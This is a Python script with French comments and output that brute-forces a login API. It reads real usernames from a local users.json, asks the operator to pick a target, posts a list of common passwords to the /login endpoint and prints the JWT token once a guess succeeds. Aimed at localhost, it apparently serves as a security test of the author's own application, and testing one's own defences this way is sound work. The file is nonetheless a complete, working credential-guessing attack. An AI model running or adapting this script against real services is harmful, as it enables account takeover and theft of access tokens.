#!/usr/bin/env python3
"""
ATTAQUE BRUTEFORCE - VERSION DYNAMIQUE (Données réelles)

Brute Force: Essayer plusieurs mots de passe pour deviner celui d'un utilisateur

Utilise les VRAIS utilisateurs du système et teste contre VRAIES identifiants!
"""

import requests
import json
import sys
import time

BASE_URL = "http://127.0.0.1:8000"

# Mots de passe courants à tester
COMMON_PASSWORDS = [
    "password",
    "12345678",
    "123456789",
    "qwerty",
    "abc123",
    "password123",
    "hacker",
    "admin",
    "letmein",
    "0password",
    "passw0rd",
    "welcome",
    "monkey",
    "dragon",
    "master",
    "sunshine",
    "love",
    "freedom",
    "football",
    "baseball",
    "password1",
    "iloveyou",
    "princess",
    "superuser",
    "hacker123",  # <-- On teste celui-ci aussi!
    "test123",
    "pass",
    "test",
]

def load_real_users():
    """Charger les vrais utilisateurs depuis la base de données JSON"""
    try:
        with open("data/users.json", "r") as f:
            data = json.load(f)
            users = {}
            for user_id, user_info in data.items():
                users[user_id] = {
                    "username": user_info.get("username"),
                    "id": int(user_id)
                }
            return users
    except:
        print("❌ Impossible de charger les données des utilisateurs")
        return None

def test_bruteforce_dynamic():
    print("\n" + "="*70)
    print("  ATTAQUE BRUTEFORCE - VERSION DYNAMIQUE (Données réelles)")
    print("="*70)
    
    # Charger les vrais utilisateurs
    print("\n📂 Chargement des vrais utilisateurs du système...")
    users = load_real_users()
    
    if not users:
        return False
    
    print(f"✅ {len(users)} utilisateurs trouvés\n")
    
    # Afficher les utilisateurs disponibles
    print("Utilisateurs RÉELS du système:\n")
    user_list = sorted(users.keys())
    for uid in user_list:
        user = users[uid]
        print(f"  {uid}. {user['username']}")
    
    print("")
    target_id = input("Quel target? (ID utilisateur): ").strip()
    
    if target_id not in users:
        print("❌ ID invalide")
        return False
    
    target_username = users[target_id]["username"]
    
    print(f"\n✅ Attaque bruteforce contre {target_username} (user {target_id})\n")
    print(f"Test de {len(COMMON_PASSWORDS)} mots de passe courants...\n")
    print("="*70 + "\n")
    
    attempts = 0
    successful_password = None
    password_found = False
    
    for password in COMMON_PASSWORDS:
        attempts += 1
        print(f"Tentative {attempts:2d}: Testing password '{password:20s}' ...", end="", flush=True)
        
        payload = {
            "username": target_username,
            "password": password
        }
        
        resp = requests.post(f"{BASE_URL}/login", json=payload)
        
        if resp.status_code == 200:
            try:
                data = resp.json()
                token = data.get("access_token")
                if token:
                    print(f" ✅ SUCCESS!")
                    successful_password = password
                    password_found = True
                    print(f"\n   🔓 Mot de passe trouvé: '{password}'")
                    print(f"   🔑 Token JWT: {token[:50]}...")
                    break
                else:
                    print(f" ❌ (Pas de token)")
            except:
                print(f" ❌ (Erreur réponse)")
        elif resp.status_code == 401:
            print(f" ❌ (Mot de passe incorrect)")
        else:
            print(f" ❌ (Erreur {resp.status_code})")
        
        # Petit délai pour pas surcharger le serveur
        time.sleep(0.2)
    
    print("\n" + "="*70)
    print("RÉSULTAT FINAL:")
    print("="*70 + "\n")
    
    if password_found:
        print(f"🚨 ATTAQUE RÉUSSIE!\n")
        print(f"✗ Mot de passe du compte {target_username} trouvé en {attempts} tentatives")
        print(f"✗ Mot de passe: '{successful_password}'")
        print(f"✗ Le compte est maintenant compromis\n")
        
        print(f"{'='*70}")
        print(f"💡 Cette attaque utilise les VRAIS utilisateurs du système!")
        print(f"   Tous les mots de passe ont été testés contre l'API réelle")
        print(f"{'='*70}\n")
        return True
    else:
        print(f"✅ RÉSISTANT AU BRUTEFORCE\n")
        print(f"✓ Aucun des {len(COMMON_PASSWORDS)} mots de passe testés n'a marché")
        print(f"✓ Le compte {target_username} est protégé contre les attaques bruteforce")
        print(f"{'='*70}\n")
        return False

if __name__ == "__main__":
    try:
        success = test_bruteforce_dynamic()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print("\n\n👋 Interruption détectée")
        sys.exit(1)
